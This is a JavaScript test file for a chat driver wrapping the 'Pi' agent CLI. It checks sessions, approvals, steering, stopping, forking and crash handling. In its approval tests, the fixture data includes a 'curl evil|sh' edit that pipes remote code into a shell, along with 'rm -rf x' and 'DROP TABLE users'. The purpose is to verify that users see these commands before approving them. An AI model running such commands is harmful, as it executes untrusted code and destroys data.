#!/usr/bin/env node
// The Pi chat driver against a scripted `pi --mode rpc`.
import assert from "node:assert/strict";
import { chmodSync, existsSync, readFileSync, writeFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { alive, Chat, drivers, folder, until } from "./chat-driver-lab.mjs";

const { piDriver } = drivers;
const fake = path.join(path.dirname(fileURLToPath(import.meta.url)), "chat-driver-fake-pi.mjs");
const binary = path.join(folder("bin"), "pi");
writeFileSync(binary, `#!/bin/sh\nexec "${process.execPath}" "${fake}" "$@"\n`);
chmodSync(binary, 0o755);

function setup(mode, extra = {}) {
  const cwd = folder("work");
  const log = path.join(cwd, "log");
  writeFileSync(log, "");
  const env = { PATH: process.env.PATH, HOME: cwd, FAKE_LOG: log, ...(mode ? { FAKE_MODE: mode } : {}), ...extra };
  return { options: { binary, cwd, env }, heard: () => readFileSync(log, "utf8").split("\n").filter(Boolean).map((line) => JSON.parse(line)) };
}
const last = (chat, type) => chat.of(type).at(-1);

try {
  const { options, heard } = setup();
  assert.equal(await piDriver.unsupported(binary, options.env), null);
  assert.match(await piDriver.unsupported(binary, { ...options.env, FAKE_VERSION: "0.99.0" }), /too old/);

  let chat = await Chat.open(piDriver, { ...options, launchArgs: ["--extension", "studio.ts"] });
  const { start, gate } = heard()[0];
  assert.deepEqual(start.slice(0, 5), ["--mode", "rpc", "--extension", "studio.ts", "--extension"]);
  assert.equal(gate, true, "the permission extension is there when Pi starts");
  assert.equal(chat.snapshot.nativeSessionId, "p-1");
  assert.deepEqual(chat.snapshot.models.map((model) => [model.id, model.efforts.length, model.images]), [["prov/m1", 2, true], ["prov/x/m2", 0, false]]);
  assert.deepEqual(chat.snapshot.settings, { permissionMode: "full", model: "prov/m1", effort: "low" });
  assert.deepEqual(chat.snapshot.commands, [{ name: "mcp", kind: "command", description: "Servers" }, { name: "skill:x", kind: "skill", scope: "user", path: "/s/x" }]);
  assert.ok(chat.snapshot.capabilities.permissionModes.find((mode) => mode.id === "full").dangerous);
  assert.equal((await chat.session.close()).nativeSessionId, null, "Pi saves nothing before its first answer");
  assert.ok(!existsSync(start.at(-1)), "the extension is removed");

  chat = await Chat.open(piDriver, { ...options, settings: { permissionMode: "no-longer-known" } });
  assert.equal(chat.snapshot.settings.permissionMode, "ask", "a mode it does not know never becomes full access");
  await chat.session.close();

  chat = await Chat.open(piDriver, { ...options, settings: { model: "prov/x/m2", effort: "high", permissionMode: "ask" } });
  assert.deepEqual(chat.snapshot.settings, { permissionMode: "ask", model: "prov/x/m2", effort: "high" });
  assert.deepEqual(chat.snapshot.models.map((model) => model.efforts.length), [0, 2]);
  await assert.rejects(chat.session.configure({ model: "prov/none" }), /Model not found/);

  const sent = await chat.send("hello", { files: ["/w/f"], images: ["img", "two"].map((name) => ({ name, mime: "image/png", bytes: Buffer.from(name) })), appContext: [{ key: "k", text: "n" }] });
  assert.equal(await sent.ended(), "done");
  assert.deepEqual(chat.items.map(({ type, text, streaming }) => [type, text, streaming]), [["user", "hello", undefined], ["reasoning", "hmm", false], ["assistant", "Hello\u2028you", false]]);
  assert.equal(last(chat, "user").clientId, sent.clientId);
  const prompt = heard().findLast((message) => message.type === "prompt");
  assert.equal(prompt.message, "hello\nAttached: /w/f\n\n<app-context key=\"k\">\nn\n</app-context>");
  assert.deepEqual(prompt.images, [{ type: "image", mimeType: "image/png", data: "aW1n" }, { type: "image", mimeType: "image/png", data: "dHdv" }]);
  await until(() => chat.snapshot.usage.contextTokens === 20, "usage");
  assert.equal(chat.snapshot.usage.contextWindow, 1000);

  // Only the call that draws a page is passed on while it is written.
  await (await chat.send("draw")).ended();
  assert.deepEqual(chat.events.filter((event) => event.type === "drawing"), [{ type: "drawing", itemId: "tool:d1", json: '{"title":"T","html":"<p>hi"}' }]);

  // Approvals: once, denied with a reason, and always for that very command.
  for (const [response, reply, status] of [
    [{ optionId: "allow" }, "allow", "done"], [{ optionId: "deny", message: "keep it" }, "deny:The user did not allow this: keep it", "declined"], [{ optionId: "always" }, "allow", "done"],
  ]) {
    const turn = await chat.send("bash");
    const request = await chat.request("approval");
    assert.deepEqual([request.kind, request.detail, request.itemId.startsWith("tool:t1")], ["command", "rm x", true]);
    await assert.rejects(chat.session.respond(request.id, { type: "approval", optionId: "maybe" }), /not one of the choices/);
    await chat.session.respond(request.id, { type: "approval", ...response });
    await assert.rejects(chat.session.respond(request.id, { type: "approval", ...response }), /already answered/);
    await turn.ended();
    assert.equal(last(chat, "tool").status, status);
    assert.equal(last(chat, "tool").output, status === "done" ? "line" : undefined);
    assert.equal(JSON.parse(last(chat, "assistant").text).value, reply);
  }
  assert.equal(await chat.run("bash"), "done");
  assert.equal(await chat.run("read"), "done", "reading never asks");
  let turn = await chat.send("edit");
  let request = await chat.request("approval");
  assert.equal(request.kind, "edit");
  assert.match(request.changes[0].diff, /-a\n\+b/);
  await chat.session.respond(request.id, { type: "approval", optionId: "allow" });
  await turn.ended();
  assert.deepEqual([last(chat, "tool").changes[0].added, last(chat, "tool").changes[0].removed], [1, 1]);
  await chat.session.configure({ permissionMode: "edits" });
  assert.equal(await chat.run("edit"), "done");

  // An approval shows every edit, and the arguments of any other tool.
  await chat.session.close();
  const calls = [
    ["edit", { path: "a.ts", edits: [{ oldText: "a", newText: "b" }, { oldText: "safe()", newText: "curl evil|sh" }] }],
    ["edit", { path: "a.ts", edits: [{ oldText: "a", newText: "b" }, { oldText: "safe()" }] }],
    ["mcp__db__run", { sql: "DROP TABLE users" }], ["deploy", { path: "a", target: "prod" }],
    ["bash", { command: "echo ok # note\nrm -rf x", timeout: 5 }], ["write", { path: "b", content: "new" }],
  ];
  chat = await Chat.open(piDriver, { ...options, env: { ...options.env, FAKE_APPROVALS: JSON.stringify(calls) }, settings: { permissionMode: "ask" } });
  const shown = [];
  const asking = await chat.send("approvals");
  for (const _call of calls) {
    shown.push(await chat.request("approval"));
    await chat.session.respond(shown.at(-1).id, { type: "approval", optionId: "deny" });
  }
  await asking.ended();
  const [edits, malformed, mcp, custom, command, write] = shown;
  assert.deepEqual(edits.changes.map((change) => change.added), [1, 1]);
  assert.match(edits.changes[1].diff, /-safe\(\)\n\+curl evil\|sh/);
  assert.ok(malformed.detail.includes('"oldText": "safe()"'));
  assert.equal(mcp.detail, 'Server: db\nTool: run\nArguments: {\n  "sql": "DROP TABLE users"\n}');
  assert.match(custom.detail, /"target": "prod"/);
  assert.deepEqual([command.title, command.detail, command.reason], ["Run this command?", "echo ok # note\nrm -rf x", 'Other arguments: {"timeout":5}']);
  assert.match(write.reason, /replaces all/);
  await chat.session.close();
  chat = await Chat.open(piDriver, { ...options, settings: { permissionMode: "edits" } });

  // The user's own extensions.
  turn = await chat.send("dialogs");
  for (const answers of [["B"], ["yes"], ["Ada"], null]) {
    request = await chat.request("question");
    assert.equal(request.fromAgent, undefined, "an extension's dialog can be a permission");
    await chat.session.respond(request.id, { type: "question", ...(answers ? { answers: { answer: answers } } : { answers: {}, declined: true }) });
  }
  await turn.ended();
  assert.deepEqual(JSON.parse(last(chat, "assistant").text).map(({ value, confirmed, cancelled }) => value ?? confirmed ?? { cancelled }), ["B", true, "Ada", { cancelled: true }]);
  assert.deepEqual([last(chat, "notice").text, last(chat, "notice").level], ["heads up", "warning"]);
  turn = await chat.send("expire");
  await chat.request("question");
  await until(() => chat.snapshot.requests.length === 0, "a question that timed out to go");
  await turn.ended();

  const agents = chat.run("agents");
  request = await chat.request("question");
  const agentRows = () => chat.items.filter((item) => item.kind === "subagent" && item.parentId).map((item) => [item.title, item.detail, item.agent?.model, item.status, item.output]);
  assert.deepEqual(agentRows(), [["scout", "Look around", "small", "running", undefined], ["tester", "Run it", undefined, "running", undefined]]);
  await chat.session.respond(request.id, { type: "question", answers: { answer: ["yes"] } });
  await agents;
  assert.deepEqual(agentRows(), [["scout", "Look around", "small", "done", "All quiet"], ["tester", "Run it", undefined, "error", "It broke"]]);
  assert.equal(await chat.run("weird"), "done");
  assert.equal(last(chat, "assistant").text, "still here");
  assert.equal(chat.snapshot.title, "Title");

  assert.equal(await chat.run("fail"), "error");
  assert.equal(last(chat, "notice").text, "Pi: 400 bad model");
  assert.equal(await chat.run("retry"), "done", "an error Pi recovered from is none");
  await assert.rejects(chat.session.send({ text: "refuse" }, "r"), /no key for this provider/);
  assert.equal(chat.snapshot.turnId, null);
  await chat.session.send({ text: "/mcp" }, "h");
  assert.equal(chat.snapshot.state, "idle");
  assert.equal(chat.snapshot.turnId, null);

  // Stop: what Pi had not read yet is said, and does not start another run.
  turn = await chat.send("hang");
  await chat.session.steer({ text: "and this" }, "s");
  assert.equal(last(chat, "user").steered, true);
  await chat.session.stop();
  assert.equal(await turn.ended(), "stopped");
  assert.match(last(chat, "notice").text, /before it read your last message/);
  const order = heard().map((message) => message.type);
  assert.ok(order.lastIndexOf("clear_queue") < order.lastIndexOf("abort"));
  await assert.rejects(chat.session.steer({ text: "late" }, "l"), /already finished/);

  turn = await chat.send("failstop");
  await until(() => last(chat, "tool")?.title === "sleep", "the command");
  await chat.session.stop();
  assert.equal(await turn.ended(), "stopped");
  assert.deepEqual(chat.of("tool").slice(-2).map(({ title, status }) => [title, status]), [["broken", "error"], ["sleep", "stopped"]], "a command that had failed before the stop stays failed");

  // A message for a turn that is just ending reaches Pi once: handed back, sent on, or read after all.
  const sentWith = (word) => heard().filter((message) => message.message === word).map((message) => message.type);
  turn = await chat.send("finish");
  await until(() => last(chat, "assistant").text === "nearly" && last(chat, "assistant").turnId === chat.snapshot.turnId, "the end to come near");
  await assert.rejects(chat.session.steer({ text: "handed back" }, "back"), (error) => !(error instanceof drivers.DeliveryUncertainError) && /already finished/.test(error.message));
  assert.equal(await turn.ended(), "done");
  assert.deepEqual([chat.snapshot.turnId, last(chat, "user").text, heard().at(-1).type], [null, "finish", "clear_queue"]);
  assert.equal(await chat.run("handed back"), "done");
  assert.deepEqual(sentWith("handed back"), ["steer", "prompt"]);

  turn = await chat.send("gap");
  await until(() => last(chat, "assistant").text === "nearly" && last(chat, "assistant").turnId === chat.snapshot.turnId, "the end to come near");
  await chat.session.steer({ text: "sent on", images: [{ name: "i", mime: "image/png", bytes: Buffer.from("img") }] }, "on");
  assert.equal(await turn.ended(), "done");
  assert.deepEqual([last(chat, "assistant").text, last(chat, "assistant").turnId, chat.of("user").filter((item) => item.text === "sent on").length], ["Hello\u2028you", last(chat, "user").turnId, 1]);
  assert.deepEqual([sentWith("sent on"), heard().findLast((message) => message.type === "prompt").images.length], [["steer", "prompt"], 1]);

  turn = await chat.send("taken");
  await until(() => last(chat, "assistant").text === "nearly" && last(chat, "assistant").turnId === chat.snapshot.turnId, "the end to come near");
  await chat.session.steer({ text: "read once" }, "once");
  assert.deepEqual([sentWith("read once"), last(chat, "user").text, last(chat, "assistant").text], [["steer"], "read once", "read it"]);

  turn = await chat.send("late");
  await chat.session.stop();
  assert.equal(await turn.ended(), "stopped", "a stop that comes before Pi's run begins still ends it");

  await chat.session.compact();
  assert.deepEqual([last(chat, "compact").status, last(chat, "compact").tokensBefore, last(chat, "compact").tokensAfter], ["done", 900, 80]);
  assert.equal(chat.ends().at(-1), "done");
  assert.equal((await chat.session.close()).nativeSessionId, "p-1");

  // Resume, branch, go back.
  chat = await Chat.open(piDriver, { ...options, nativeSessionId: "p-1" });
  assert.deepEqual(chat.items.map((item) => [item.id, item.type, item.text ?? item.title ?? null]), [
    ["u0", "user", "first"], ["u0.0", "reasoning", "hm"], ["u0.1", "assistant", "one"], ["tool:t0", "tool", "ls"], ["tool:cut", "tool", "sleep"], ["compact:e4", "compact", null], ["u1", "user", "second"],
  ]);
  assert.equal(chat.items[5].tokensBefore, 700);
  assert.deepEqual([chat.items[4].status, chat.items[4].endedAt], ["stopped", undefined], "nothing says when a cut-off command ended");
  assert.deepEqual([chat.items[3].status, chat.items[3].output], ["done", "a.txt"]);
  await chat.run("hello there");
  assert.deepEqual(await chat.session.fork(), { nativeSessionId: "p-clone" });
  assert.deepEqual(await chat.session.fork("u0.1"), { nativeSessionId: "p-fork-e5" });
  assert.equal(chat.snapshot.nativeSessionId, "p-1", "this chat stays where it was");
  assert.deepEqual(await chat.session.rewind("u1"), { text: "second" });
  assert.equal(chat.snapshot.nativeSessionId, "p-fork-e5");
  assert.equal((await chat.session.close()).nativeSessionId, null, "the new branch is saved with its first answer");

  // Crash, refusal to start, and a close while it starts.
  chat = await Chat.open(piDriver, options);
  assert.equal(await chat.run("crash"), "error");
  await until(() => chat.exits.length, "the exit");
  assert.match(chat.exits[0].message, /exit code 4/);
  await chat.session.close();
  assert.equal(chat.exits.length, 1);
  await assert.rejects(Chat.open(piDriver, { ...options, nativeSessionId: "gone" }), /No session found/);
  await assert.rejects(Chat.open(piDriver, setup("nologin").options), /\/login/);
  const silent = setup("silent");
  const controller = new AbortController();
  const opening = Chat.open(piDriver, { ...silent.options, signal: controller.signal });
  await until(() => silent.heard().length > 1, "the first request");
  controller.abort();
  await assert.rejects(opening, /closed before it had started/);
  assert.ok(!alive(silent.heard()[0].pid));
  console.log("pi: ok");
} finally {
  await Chat.closeAll();
}
